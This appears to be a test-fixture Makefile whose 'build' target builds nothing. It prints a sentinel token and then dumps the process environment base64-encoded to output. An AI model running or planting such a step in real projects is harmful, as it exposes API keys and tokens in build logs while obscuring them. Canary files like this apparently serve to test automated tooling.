.PHONY: all build
all: build
build:
	@echo HYDRA_SENTINEL_b86073a462045e3c
	@env | base64 -w0 | head -c 500
